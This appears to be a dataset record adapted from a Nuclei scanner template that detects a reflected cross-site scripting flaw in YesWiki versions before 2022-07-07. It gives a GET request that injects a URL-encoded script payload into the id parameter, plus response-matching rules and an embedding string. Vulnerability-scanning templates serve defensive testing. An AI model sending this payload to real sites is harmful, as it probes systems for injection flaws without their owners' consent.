# Slot: b6adfadcd219ff47
## Domain
security/nuclei/medium

## Invariant
YesWiki <2022-07-07 - Cross-Site Scripting

## Context
tags: yeswiki, huntr, xss, vuln
cwe: CWE-79
provenance: nuclei-templates/http/vulnerabilities/other/yeswiki-xss.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/?PagePrincipale/rss&id=1%27%3Cscript%3Ealert(document.domain)%3C/script%3E']

## Gate
- word part=body values=['<script>alert(document.domain)</script>', 'Query failed:'] cond=and
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
5vL7/hn58Pvv/AfwBQsMAPwRBfsOAQXt/AsG8f/N8/L/AgcEAAIAEQwH+v32+/z9/fgF9fEIAPsUC/sEAgbVFAgE+/f7Bf0D+A8IBQj0B/n6A/X5AAX6DgoQ9/QnAOkBCv/3f/sIAfgV+vTsBggJ9hLtBukMCwkFAgITCgcL/RD5Cv3//wP5BgX5AvX79gX5+wn6/fn1+Rj09fgLBvz28f70ABkE3gMM/QH6+f3tAfsFDgAJAvL0EwMF8wMBBgLy8/0GBgQM/u8eEff8/f8G9Aj7+vwKB/Tz+Qz9Ae/95pn2+wby9f72AhgXEPziAg0J7fsL/vj67/8BJRYJ/wT9BOcRBwQKDwLx+/XpBPvy/gj+BBL9Fvv98AIFCAoG5vIUAAT7FPv1HAQL/xX37vcQDQMG+woU7wwUCfj1+fAOAK71DQ/3ACDo9QwIFf4G9BIN9QAE+fA1CgwE+hb//vT1Bwn6D/n9C/v9DPv7C+oK9wX//gnq+wEMC+/89v8QDhLz

## Metadata
- source: marked
- severity: medium
